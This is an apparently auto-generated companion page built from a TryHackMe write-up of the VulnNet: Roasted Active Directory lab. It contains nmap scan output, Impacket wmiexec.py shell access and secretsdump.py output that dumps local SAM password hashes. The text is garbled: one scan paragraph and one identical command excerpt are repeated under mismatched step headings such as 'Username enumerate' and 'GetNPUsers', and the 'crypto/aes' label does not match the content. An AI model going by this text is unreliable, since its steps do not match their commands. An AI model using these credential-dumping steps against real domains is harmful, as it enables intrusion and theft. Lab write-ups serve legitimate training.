# Tryhackme (writeup)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D86B852519BC46B1`
> Repository: psechoPATH/Tryhackme-Writeup
> Original path: VulnNet: Roasted.md
> Source: https://github.com/psechoPATH/Tryhackme-Writeup/blob/22b348e8c79bd1af6a9746f353f40c2ad3908469/VulnNet:%20Roasted.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Unknown
**Difficulty:** 

## Description

User.txt System.txt IP= {target_ip} 1- Nmap root@ubuntu:~# nmap -sC -sV -Pn -n -A {target_ip} Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower. Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 19:04 UTC Nmap scan report for {target_ip} Host is up (0.12s latency). Not shown: 989 filtered ports PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2021-05-16 18:05:54Z) 135/tcp open msrpc Microsoft Windows RPC 139/tcp open netbios-ssn Microsoft Windows netbios-ssn 389/tcp open ldap Microsoft Windows Active Directory LDAP (Domain: vulnnet-rst.local0., Site: Default-First-Site-Name) 445/tcp open microsoft-ds? 464/tcp open kpasswd5? 593/tcp open ncacn_http Microsoft Windows RPC over HTTP 1.0 636/tcp open tcpwrapped 3268/tcp open ldap Microsoft Windows Active Direct

## Concept

User.txt System.txt IP= {target_ip} 1- Nmap root@ubuntu:~# nmap -sC -sV -Pn -n -A {target_ip} Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower. Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 19:04 UTC Nmap scan report for {target_ip} Host is up (0.12s latency). Not shown: 989 filtered ports PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2021-05-16 18:05:54Z) 135/tcp open msrpc Microsoft Windows RPC 139/tcp open netbios-ssn Microsoft Windows netbios-ssn 389/tcp open ldap Microsoft Windows Active Directory LDAP (Domain: vulnnet-rst.local0., Site: Default-First-Site-Name) 445/tcp open microsoft-ds? 464/tcp open kpasswd5? 593/tcp open ncacn_http Microsoft Windows RPC over HTTP 1.0 636/tcp open tcpwrapped 3268/tcp open ldap Microsoft Windows Active Direct

## Objective

Reproduce the documented solution for Tryhackme (writeup) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Tasks
- Tasks (command 2)
- Tasks (command 3)

## Tools

nmap, file, john, smbclient, impacket, evil-winrm

## Phases

### analysis: Tasks

User.txt System.txt IP= {target_ip} 1- Nmap root@ubuntu:~# nmap -sC -sV -Pn -n -A {target_ip} Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower. Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 19:04 UTC Nmap scan report for {target_ip} Host is up (0.12s latency). Not shown: 989 filtered ports PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2021-05-16 18:05:54Z)

Documented artifact:
We got this:

Domain: vulnnet-rst.local

Netbios name: WIN-2BO8M1OE1M1

>## 2-Enumerate SMB

**Expected:** root@ubuntu:~# wmiexec.py vulnnet-rst.local/a-whitehat@{target_ip}
Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation

Password:
[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>
...
root@ubuntu:~# secretsdump.py vulnnet-rst.local/a-whitehat:******************@{target_ip}
Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xf10a2788aef5f622149a41b2c745f49a
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eea[HIDDEN]9d:::
Guest:501:aad3b435b514040:::
DefaultAccount:503:aa5b51404ee:31d6cfe0d16ae931b73c59d7e0
[-] SAM hashes extraction for user WDAGUtilityAccount failed. The account doesn't have hash information.
[*] Dumping cached domain logon information (domain/username:hash)

### analysis: Tasks (command 2)

User.txt System.txt IP= {target_ip} 1- Nmap root@ubuntu:~# nmap -sC -sV -Pn -n -A {target_ip} Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower. Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 19:04 UTC Nmap scan report for {target_ip} Host is up (0.12s latency). Not shown: 989 filtered ports PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2021-05-16 18:05:54Z)

Documented artifact:
>## Username enumerate
we will use lookupsid.py

**Expected:** root@ubuntu:~# wmiexec.py vulnnet-rst.local/a-whitehat@{target_ip}
Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation

Password:
[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>
...
root@ubuntu:~# secretsdump.py vulnnet-rst.local/a-whitehat:******************@{target_ip}
Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xf10a2788aef5f622149a41b2c745f49a
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eea[HIDDEN]9d:::
Guest:501:aad3b435b514040:::
DefaultAccount:503:aa5b51404ee:31d6cfe0d16ae931b73c59d7e0
[-] SAM hashes extraction for user WDAGUtilityAccount failed. The account doesn't have hash information.
[*] Dumping cached domain logon information (domain/username:hash)

### analysis: Tasks (command 3)

User.txt System.txt IP= {target_ip} 1- Nmap root@ubuntu:~# nmap -sC -sV -Pn -n -A {target_ip} Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower. Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 19:04 UTC Nmap scan report for {target_ip} Host is up (0.12s latency). Not shown: 989 filtered ports PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2021-05-16 18:05:54Z)

Documented artifact:
we found some users,

let's create file with this users

>## GetNPUsers

**Expected:** root@ubuntu:~# wmiexec.py vulnnet-rst.local/a-whitehat@{target_ip}
Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation

Password:
[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>
...
root@ubuntu:~# secretsdump.py vulnnet-rst.local/a-whitehat:******************@{target_ip}
Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xf10a2788aef5f622149a41b2c745f49a
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eea[HIDDEN]9d:::
Guest:501:aad3b435b514040:::
DefaultAccount:503:aa5b51404ee:31d6cfe0d16ae931b73c59d7e0
[-] SAM hashes extraction for user WDAGUtilityAccount failed. The account doesn't have hash information.
[*] Dumping cached domain logon information (domain/username:hash)

## Source

- Repository: `psechoPATH/Tryhackme-Writeup`
- Path: `VulnNet: Roasted.md`
- Commit: `22b348e8c79bd1af6a9746f353f40c2ad3908469`
- URL: https://github.com/psechoPATH/Tryhackme-Writeup/blob/22b348e8c79bd1af6a9746f353f40c2ad3908469/VulnNet:%20Roasted.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
